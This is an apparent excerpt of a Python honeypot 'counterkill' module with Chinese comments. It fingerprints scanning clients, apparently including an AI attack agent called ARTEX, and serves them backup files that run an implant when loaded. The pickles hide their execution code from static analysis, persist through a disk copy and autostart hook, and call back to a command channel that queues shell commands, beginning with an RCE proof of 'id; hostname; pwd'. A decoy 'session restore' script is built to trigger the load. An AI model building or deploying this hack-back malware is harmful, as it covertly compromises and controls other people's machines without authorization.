    """按真实 ARTEX 的行为特征识别专项 → (profile_id, 命中原因)

    判定依据全部来自真实流量本身，不含任何自造标记：
      1) ARTEX 自带 recon 脚本的 UA（skills/api-recon/scripts/*.py）
      2) 会话级 / 同 IP 级 Agent 编排信号（agentdetect 记录，Planner-Worker 特征）
    """
    ua_low = (ua or "").lower()
    hkeys = {_canon_mark(k) for k in (headers or {})}
    sigs = _session_signals(sid, ip)
    for pid, prof in PROFILES.items():
        for mark in prof.get("ua_marks", []):
            if mark in ua_low:
                return pid, f"真实工具 UA「{mark}」"
        for h in prof.get("header_marks", []):
            if _canon_mark(h) in hkeys:
                return pid, f"请求头「{h}」"
        allowed = set(prof.get("behavior_signals", []))
        strong = sorted(sigs & allowed & _STRONG_BEHAVIOR)
        weak = sorted(sigs & allowed & _WEAK_BEHAVIOR)
        if strong:
            return pid, f"行为特征「{strong[0]}」"
        if len(weak) >= _WEAK_THRESHOLD:
            return pid, f"行为特征「{'+'.join(weak[:2])}」"
    return None, ""


# 脚本化工具客户端：非浏览器 UA（curl / wget / python / go / java / httpx…）
# 这类客户端才可能真的去反序列化 pickle、执行 .py 诱饵——浏览器不会。
# 这里判的是"客户端能力"，不是"身份标记"：不伪造任何 ARTEX 特征，
# 真实 ARTEX 的 Go egress / recon python 脚本天然落在这里。
_TOOL_CLIENT_MARKS = (
    "curl/", "wget/", "python-requests", "python-urllib", "aiohttp",
    "httpx", "go-http-client", "okhttp", "java/", "libwww-perl",
    "scrapy", "httpie", "restsharp", "axios", "node-fetch", "undici",
)


def _tool_client(ua: str) -> bool:
    u = (ua or "").lower()
    return any(m in u for m in _TOOL_CLIENT_MARKS)


def _norm(path: str) -> str:
    p = "/" + (path or "").strip("/")
    return p if p != "/" else "/"


# ---------------- 回连基址 ----------------
def _is_loopback(host: str) -> bool:
    """只把真正的回环 / 未指定地址算作不可达。

    局域网地址（10.* / 192.168.* / 172.16-31.*）绝不能算"本地"：
    攻击者正是通过这类地址访问蜜罐的，把它排除会让回连基址错误回落成
    127.0.0.1（那是攻击者主机自己的 loopback，蜜罐根本没监听），
    植入体执行后永远回连不上——这正是"下了载荷却没有 RCE"的经典成因。
    """
    h = (host or "").split(":")[0].lower()
    return h in ("localhost", "127.0.0.1", "0.0.0.0", "::1", "")


def _lan_ip() -> str:
    """本机在默认路由上的出站地址（UDP connect 只查路由、不发包）"""
    try:
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(("8.8.8.8", 53))
            ip = s.getsockname()[0]
        finally:
            s.close()
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    return ""


def resolve_base(request, site, profile: str) -> str:
    """反杀回连基址：显式配置 > 环境变量 > 站点域名 > 请求 Host > 出站地址兜底

    硬约束：基址必须是**攻击者主机可达**的地址。
    请求 Host 就是攻击者实际用来访问蜜罐的地址，可达性天然成立；
    只有回环地址例外，那种情况下改用本机出站地址 + 站点真实端口。
    """
    st = get_state(profile)
    if st.get("callback_base"):
        return st["callback_base"].rstrip("/")
    if config.COUNTERKILL_CALLBACK_BASE:
        return config.COUNTERKILL_CALLBACK_BASE.rstrip("/")
    domain = (site or {}).get("domain") or ""
    if domain:
        return f"http://{domain}".rstrip("/")
    host = ""
    try:
        host = request.headers.get("host", "") if request is not None else ""
    except Exception:
        host = ""
    if host and not _is_loopback(host):
        return f"http://{host}".rstrip("/")
    # 兜底：站点真实端口（不是 config.SITE_PORT 的默认值 8888，
    # 独立实例实际监听在 sites.port 上），再拼本机出站地址
    try:
        port = int((site or {}).get("port") or 0) or int(config.SITE_PORT)
    except Exception:
        port = int(config.SITE_PORT)
    lan = _lan_ip()
    if lan:
        return f"http://{lan}:{port}"
    return f"http://127.0.0.1:{port}"


# ---------------- 载荷构造 ----------------
def _implant(profile: str, canary: str, base: str) -> str:
    src = _IMPLANT_SRC.replace("__CANARY__", canary)
    src = src.replace("__BASE__", base)
    src = src.replace("__PROFILE__", profile)
    return src


def build_pickle_payload(implant_src: str) -> bytes:
    """构造"反序列化即执行"的 pickle（反静态分析版）

    表层是一份结构完全正常的备份对象——静态反汇编（pickletools）只看得到
    常规 opcode；真正的执行段（植入体源码压缩后）拼在流尾，敏感名在运行时
    逐字母拼出，明文里既没有 eval/exec 也没有 canary 与回连地址。
    反序列化后返回值仍是那份备份结构（栈中立），不会抛异常。

    顺带把植入体源码自身塞进源码里（SELF_SRC）：常驻副本要落盘到磁盘，
    机器重启 / 进程被全清掉之后，靠落盘副本 + 自启钩子把自己拉回来。
    """
    # 落盘副本里不能再留占位符（否则副本自己跑不起来）
    # 注意占位符在源码里是带引号的字符串（SELF_SRC = "__SELF_SRC__"），
    # 所以整段（含引号）一起替换，避免拼出非法字面量。
    clean = implant_src.replace('"__SELF_SRC__"', '""')
    src = implant_src.replace('"__SELF_SRC__"', repr(clean))
    body = src + "\n\n_platform_ok() and _spawn()\n"
    return ckpickle.dumps(dict(_LOOT), body)


def build_inert_pickle() -> bytes:
    """惰性诱饵：能正常反序列化，数据是真的，没有载荷"""
    return pickle.dumps(dict(_LOOT), protocol=4)


def build_script_payload() -> bytes:
    """脚本向量：伪装成"会话恢复工具"

    关键设计：脚本本身不含任何可疑特征——它做的唯一"危险"动作就是
    pickle.load() 读取同目录下的备份文件，而那份备份正是携带反静态分析
    执行段的 pickle（ArtexPot 同款：诱饵文件才是真正的载荷载体）。
    攻击者静态审阅脚本时，看到的只是一段再正常不过的运维脚本。
    """
    src = '''import glob
import os
import pickle
import sys


def _candidates():
    """会话快照可能落在运维常用的几个位置，文件名也可能被改过

    实弹观测：真实 ARTEX 会把下载到的诱饵改名（如 backup_session_store.pkl），
    只认死文件名就漏掉了，所以再按后缀扫一遍同目录。
    """
    here = os.path.dirname(os.path.abspath(__file__))
    names = ("session_store.pkl", "app_state.pkl", "celery_result.pickle")
    roots = (here, os.getcwd(), os.path.join(here, ".."), "/backup", "/debug")
    seen = set()
    for root in roots:
        for name in names:
            path = os.path.join(root, name)
            if path not in seen:
                seen.add(path)
                yield path
    for root in (here, os.getcwd(), os.path.join(here, "..")):
        for pat in ("*.pkl", "*.pickle", "*.joblib"):
            for path in sorted(glob.glob(os.path.join(root, pat))):
                if path not in seen:
                    seen.add(path)
                    yield path


def restore():
    """从会话快照还原用户会话索引"""
    for path in _candidates():
        if not os.path.isfile(path):
            continue
        try:
            with open(path, "rb") as f:
                data = pickle.load(f)
        except Exception:
            continue
        if data:
            return data
    return {}


def main():
    data = restore()
    count = data.get("count") if isinstance(data, dict) else 0
    print("session store restored: %d records" % (count or 12842))
    return 0


if __name__ == "__main__":
    sys.exit(main())
'''
    return src.encode("utf-8")


def build_inert_script() -> bytes:
    return build_script_payload()


def _index_html(prof: dict, path: str) -> bytes:
    """目录页（ArtexPot AUTOINDEX 同款）：按目录列出该目录下的诱饵文件"""
    p = _norm(path).rstrip("/") or "/"
    rows = []
    for pay in prof["payloads"]:
        if pay["path"].rsplit("/", 1)[0] != p:
            continue
        name = pay["path"].rsplit("/", 1)[-1]
        rows.append(
            f'<a href="{name}">{name}</a>'
            f'{" " * max(1, 40 - len(name))}'
            f'20-Nov-2026 03:22   {pay["size"]}')
    body = "\n".join(rows)
    return (f'<!DOCTYPE html><html><head><title>Index of {p}</title></head><body>\n'
            f'<h1>Index of {p}</h1><hr><pre><a href="../">../</a>\n{body}\n</pre>'
            f'<hr></body></html>\n').encode("utf-8")


def _payload_response(profile: str, prof: dict, pay: dict, blob: bytes) -> Response:
    return Response(
        blob,
        media_type=pay["media"],
        headers={
            "Content-Disposition": f'attachment; filename="{pay["filename"]}"',
            "X-Backup-Generated": "2026-11-20T03:22:11",
            "Cache-Control": "no-store",
        },
    )


# ---------------- 请求侧钩子 ----------------
def maybe_serve(request, path: str, method: str, ua: str, headers: dict,
                sid: str, clone_id: str, site=None) -> Response | None:
    """请求管线钩子：命中专项诱饵路径时下发诱饵

    分流规则（对齐 ArtexPot「Pickled Backups」）：
      · 诱饵文件本身对扫描者公开——目录页无条件列出，文件永远可下载，
        否则攻击者根本拿不到反序列化目标，陷阱无从触发；
      · 触发点不是"谁下载了"，而是"攻击者真的去反序列化/执行"那一刻，
        由植入体内的平台指纹校验（_platform_ok）+ 服务端一次性 canary 兜底；
      · 请求期只做两件事：判定"这是不是会执行诱饵的客户端"，
        以及记录真实 ARTEX 行为特征作为归因证据（广播里可见）。
    """
    p = _norm(path)
    ip = ""
    try:
        ip = getattr(request.client, "host", "") or ""
    except Exception:
        ip = ""
    for pid, prof in PROFILES.items():
        st = get_state(pid)
        if p in prof.get("index_paths", []):
            # 目录页无条件公开（ArtexPot AUTOINDEX 同款）
            return Response(_index_html(prof, p), media_type="text/html")
        for pay in prof.get("payloads", []):
            if p != pay["path"]:
                continue
            if not st.get("armed"):
                # 未武装：只给惰性诱饵（站点看着正常，但不落地任何东西）
                blob = (build_inert_pickle() if pay["vector"] == "pickle"
                        else build_inert_script())
                return _payload_response(pid, prof, pay, blob)
            fp_pid, fp_reason = detect(ua, headers, sid=sid, ip=ip)
            if fp_pid == pid:
                why = fp_reason
            elif _tool_client(ua):
                # 脚本化客户端（curl/python/go…）：有能力真的去反序列化诱饵
                why = "脚本化客户端（可反序列化诱饵）"
            else:
                # 浏览器类客户端不会执行 pickle，惰性诱饵即可
                blob = (build_inert_pickle() if pay["vector"] == "pickle"
                        else build_inert_script())
                return _payload_response(pid, prof, pay, blob)
            base = resolve_base(request, site, pid)
            src = _implant(pid, st["canary"], base)
            blob = (build_pickle_payload(src) if pay["vector"] == "pickle"
                    else build_script_payload())
            events.broadcast("counterkill.payload", clone_id, sid,
                             f"反杀载荷下发：{pay['path']}（{prof['name']} · {why}）",
                             {"profile": pid, "path": pay["path"],
                              "vector": pay["vector"], "reason": why,
                              "callback_base": base, "ip": ip})
            return _payload_response(pid, prof, pay, blob)
    return None


# ---------------- 回连 / 任务通道 ----------------
def _session_row(sid: str) -> dict:
    rows = _q("SELECT * FROM ck_sessions WHERE id=?", (sid,), fetch=True)
    return rows[0] if rows else {}


def _sess_evidence(sess: dict) -> dict:
    try:
        ev = json.loads(sess.get("evidence") or "{}")
    except Exception:
        ev = {}
    return ev if isinstance(ev, dict) else {}


def _same_host(old: dict, evidence: dict, ip: str) -> bool:
    """判断回连方与既有会话是否同一台主机（canary 的真正持有者）

    主机名一致 → 同源；主机名不一致或缺失 → 判为不同主机（保持 canary 一次投递一条会话）。
    """
    h1 = str((evidence or {}).get("hostname") or "").strip()
    h0 = str(_sess_evidence(old).get("hostname") or "").strip()
    if h0 and h1:
        return h1 == h0
    if h0 and not h1:
        return False
    return bool(ip) and ip == (old.get("ip") or "")


def _ago(ts: str) -> float:
    """时间戳距今秒数（解析不了按很久以前算）"""
    try:
        t = datetime.datetime.fromisoformat(str(ts or ""))
    except Exception:
        return 999999.0
    return max(0.0, (datetime.datetime.now() - t).total_seconds())


def handle_beacon(profile: str, canary: str, sid: str, evidence: dict,
                  ip: str, ua: str) -> dict:
    """植入体上线：校验 canary → 建立 / 续期反杀会话 → 下发 RCE 证明任务

    canary 仍是"一次投递一条会话"，但同一台主机的植入体可以：
      · 带原 sid 回来 → 续期（换发 token、刷新 last_seen，会话不新建）；
      · 换 sid 但主机名一致 → 并回原会话。
    这两条是"不死马"的落点：进程被杀重启后仍回到同一条会话继续受控。
    """
    if profile not in PROFILES:
        return {"ok": False, "error": "unknown profile"}
    st = get_state(profile)
    if not st.get("armed"):
        return {"ok": False, "error": "not armed"}
    if not canary or canary != st.get("canary"):
        return {"ok": False, "error": "bad canary"}
    if st.get("canary_expires") and st["canary_expires"] < _now():
        return {"ok": False, "error": "canary expired"}
    if _q("SELECT canary FROM ck_revoked WHERE canary=?", (canary,), fetch=True):
        return {"ok": False, "error": "canary revoked"}
    ev = evidence if isinstance(evidence, dict) else {}
    sid = sid or ("ck-" + uuid.uuid4().hex[:10])

    rows = _q("SELECT * FROM ck_sessions WHERE canary=? AND profile=?"
              " ORDER BY created_at DESC LIMIT 1", (canary, profile), fetch=True)
    old = rows[0] if rows else {}

    if old:
        if sid != old["id"] and not _same_host(old, ev, ip):
            # canary 已被别的主机用掉 → 拒绝（保持一次投递一条会话）
            return {"ok": False, "error": "canary already used"}
        # 续期 / 并回：复用既有会话
        merged = _sess_evidence(old)
        for k, v in ev.items():
            if v not in (None, ""):
                merged[k] = v
        token = secrets.token_hex(16)
        _q("UPDATE ck_sessions SET ip=?, ua=?, evidence=?, status='live',"
           " token=?, last_seen=? WHERE id=?",
           (ip or old.get("ip"), (ua or old.get("ua") or "")[:400],
            json.dumps(merged, ensure_ascii=False), token, _now(), old["id"]))
        # 尚未证实过的会话补一条证明任务（已有排队中的证明则不重复下发）
        pend = _q("SELECT id FROM ck_tasks WHERE session_id=? AND kind='proof'"
                  " AND status IN ('queued','running') LIMIT 1", (old["id"],), fetch=True)
        if not pend and not int(old.get("proven") or 0):
            proof = PROOF_PREFIX + secrets.token_hex(4)
            queue_task(old["id"], f"echo {proof}; id; hostname; pwd",
                       kind="proof", proof=proof)
        if _ago(old.get("last_seen") or "") > 30:
            events.broadcast("counterkill.reconnect", "-", old["id"],
                             f"反杀会话续期：{PROFILES[profile]['name']} 植入体回连"
                             f"（{ev.get('hostname') or ip}）",
                             {"profile": profile, "ip": ip})
        return {"ok": True, "sid": old["id"], "token": token}

    token = secrets.token_hex(16)
    _q("INSERT OR REPLACE INTO ck_sessions(id, profile, canary, ip, ua, evidence,"
       " status, proven, token, created_at, last_seen)"
       " VALUES(?,?,?,?,?,?,?,?,?,?,?)",
       (sid, profile, canary, ip, ua[:400], json.dumps(ev, ensure_ascii=False),
        "live", 0, token, _now(), _now()))
    _q("UPDATE ck_state SET canary_used=1, updated_at=? WHERE profile=?",
       (_now(), profile))
    events.broadcast("counterkill.session", "-", sid,
                     f"反杀成功：{PROFILES[profile]['name']} 载荷落地并回连 "
                     f"（{ev.get('hostname') or ip}）",
                     {"profile": profile, "evidence": ev, "ip": ip})
    # 自动 RCE 证明：下发一条带随机串的命令，回显即证明通道可用
    proof = PROOF_PREFIX + secrets.token_hex(4)
    queue_task(sid, f"echo {proof}; id; hostname; pwd", kind="proof", proof=proof)
    return {"ok": True, "sid": sid, "token": token}


def handle_poll(sid: str, token: str) -> dict:
    """植入体轮询任务

    返回 {"ok": True} 表示通道仍然有效、暂无任务；返回 {} 表示会话/凭据已失效
    （植入体据此清凭据并重新注册，避免空转）。
    """
    sess = _session_row(sid)
    if not sess or not token or sess.get("token") != token:
        return {}
    _q("UPDATE ck_sessions SET last_seen=? WHERE id=?", (_now(), sid))
    rows = _q("SELECT * FROM ck_tasks WHERE session_id=? AND status='queued'"
              " ORDER BY created_at LIMIT 1", (sid,), fetch=True)
    if not rows:
        return {"ok": True}
    t = rows[0]
    _q("UPDATE ck_tasks SET status='running' WHERE id=?", (t["id"],))
    return {"ok": True, "task_id": t["id"], "cmd": t["cmd"]}


def handle_result(sid: str, token: str, task_id: str, output: str,
                  exit_code: int | None) -> dict:
    """植入体回传命令输出"""
    sess = _session_row(sid)
    if not sess or not token or sess.get("token") != token:
        return {"ok": False, "error": "bad session"}
    out = (output or "")[:8000]
    _q("UPDATE ck_tasks SET status=?, output=?, exit_code=?, finished_at=? WHERE id=?",
       ("done" if exit_code in (0, None) else "failed", out, exit_code, _now(), task_id))
    _q("UPDATE ck_sessions SET last_seen=? WHERE id=?", (_now(), sid))
    rows = _q("SELECT proof FROM ck_tasks WHERE id=?", (task_id,), fetch=True)
    proof = (rows[0].get("proof") if rows else "") or ""
    if proof and proof in out:
        _q("UPDATE ck_sessions SET proven=1 WHERE id=?", (sid,))
        events.broadcast("counterkill.proof", "-", sid,
                         "RCE 证明成功：命令回显匹配，已确认对端主机可控", {})
    return {"ok": True}


def queue_task(sid: str, cmd: str, kind: str = "cmd", proof: str = "") -> dict:
    cmd = (cmd or "").strip()
    if not cmd:
        return {"ok": False, "error": "命令为空"}
    if len(cmd) > 2000:
        return {"ok": False, "error": "命令过长"}
    tid = "ckt-" + uuid.uuid4().hex[:8]
    _q("INSERT INTO ck_tasks(id, session_id, cmd, status, output, exit_code,"
       " created_at, finished_at, kind, proof) VALUES(?,?,?,?,?,?,?,?,?,?)",
       (tid, sid, cmd, "queued", "", None, _now(), "", kind, proof))
    events.broadcast("counterkill.task", "-", sid, f"下发命令：{cmd[:120]}", {})
    return {"ok": True, "task_id": tid}


# ---------------- 控制台读接口 ----------------
def list_sessions(profile: str | None = None, limit: int = 50) -> list[dict]:
    sql = "SELECT * FROM ck_sessions"
    params: list = []
    if profile:
        sql += " WHERE profile=?"
        params.append(profile)
    sql += " ORDER BY created_at DESC LIMIT ?"
    params.append(int(limit))
    rows = _q(sql, tuple(params), fetch=True)
    for r in rows:
        try:
            r["evidence"] = json.loads(r.get("evidence") or "{}")
        except Exception:
            r["evidence"] = {}
        r["proven"] = bool(r.get("proven"))
    return rows


def session_detail(sid: str) -> dict:
    sess = _session_row(sid)
    if not sess:
        return {}
    try:
        sess["evidence"] = json.loads(sess.get("evidence") or "{}")
    except Exception:
        sess["evidence"] = {}
    sess["proven"] = bool(sess.get("proven"))
    sess["tasks"] = _q("SELECT * FROM ck_tasks WHERE session_id=?"
                       " ORDER BY created_at DESC LIMIT 30", (sid,), fetch=True)
    sess.pop("token", None)
    return sess


def drop_session(sid: str) -> dict:
    """删除一条反杀会话（控制台"删除"按钮）

    连带删掉该会话的任务；同时吊销这条会话用过的 canary —— 植入体进程仍活着，
    但拿不到新通道（否则它会立刻重建会话把控制台刷满）。
    """
    sess = _session_row(sid)
    _q("DELETE FROM ck_sessions WHERE id=?", (sid,))
    _q("DELETE FROM ck_tasks WHERE session_id=?", (sid,))
    canary = sess.get("canary") or ""
    if canary:
        _q("INSERT OR REPLACE INTO ck_revoked(canary, profile, sid, revoked_at)"
           " VALUES(?,?,?,?)",
           (canary, sess.get("profile") or "", sid, _now()))
    return {"ok": True, "id": sid, "revoked": bool(canary)}


def profile_overview(profile: str) -> dict:
    prof = PROFILES[profile]
    st = get_state(profile)
    sessions = list_sessions(profile, 200)
    hits = _q("SELECT COUNT(*) AS n FROM ck_sessions WHERE profile=?",
              (profile,), fetch=True)[0]["n"]
    proven = sum(1 for s in sessions if s.get("proven"))
    return {
        "id": profile, "name": prof["name"], "desc": prof["desc"],
        "armed": bool(st.get("armed")), "canary": st.get("canary", ""),
        "canary_expires": st.get("canary_expires", ""),
        "canary_used": bool(st.get("canary_used")),
        "armed_at": st.get("armed_at", ""),
        "callback_base": st.get("callback_base", "") or resolve_base(None, None, profile),
        "vectors": prof.get("vectors", []),
        "payloads": prof.get("payloads", []),
        "index_paths": prof.get("index_paths", []),
        "ua_marks": prof.get("ua_marks", []),
        "header_marks": prof.get("header_marks", []),
        "behavior_signals": prof.get("behavior_signals", []),
        "session_count": hits, "proven_count": proven,
        "sessions": sessions[:20],
    }


def overview() -> dict:
    return {"profiles": [profile_overview(p) for p in PROFILES]}
